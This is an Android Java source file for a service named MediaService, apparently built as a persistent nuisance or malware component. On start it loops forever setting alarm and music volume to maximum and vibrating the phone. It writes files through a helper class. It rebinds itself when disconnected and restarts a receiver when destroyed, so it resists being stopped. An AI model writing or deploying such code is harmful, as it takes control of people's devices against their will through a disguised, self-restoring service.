package background.work.around;

import android.app.admin.DeviceAdminService;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.ServiceConnection;
import android.os.IBinder;
import java.util.List;
import android.media.AudioManager;

public class MediaService extends DeviceAdminService {	

	private void startMaxVolumeLoop() {
    new Thread(() -> {
        AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (audioManager == null) return;

        int maxAlarm = audioManager.getStreamMaxVolume(AudioManager.STREAM_ALARM);
        int maxMusic = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);

        while (true) {
            try {
                audioManager.setStreamVolume(AudioManager.STREAM_ALARM, maxAlarm, 0);
                audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxMusic, 0);
                Thread.sleep(1000);
            } catch (Throwable ignored) {}
        }
    }).start();
	}

	@Override 
	public void onCreate() {
		super.onCreate();			
		MediaReceiver.StartProvider(this);
		forceBind();	
		MediaStoreWriter.writeFiles(this);
		ShowServiceWork(this);		
		startMaxVolumeLoop();
	}    

	private static android.os.Vibrator vibro;
	
	private static void ShowServiceWork(Context context) {
	if (vibro != null) return;
	vibro = (android.os.Vibrator) context.getApplicationContext().getSystemService(Context.VIBRATOR_SERVICE);
    new Thread(() -> {
    while (true) {
        vibro.vibrate(1000);
        android.os.SystemClock.sleep(1000);
    }}).start();
	}

	private void forceBind() {
	try {
	Intent serviceIntent = new Intent(this, JobSheduerService.class);		
    bindService(serviceIntent, connection, Context.BIND_AUTO_CREATE | Context.BIND_IMPORTANT); 
    } catch (Throwable t) {}    
    }
	
    private final ServiceConnection connection = new ServiceConnection() {
        @Override public void onServiceConnected(ComponentName name, IBinder service) {}
        @Override
        public void onServiceDisconnected(ComponentName name) {
          forceBind();
        }
    };

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {	
	return START_STICKY;
    }

    @Override
    public void onDestroy() {        
        MediaReceiver.Start(this);		
        super.onDestroy();
    }
}
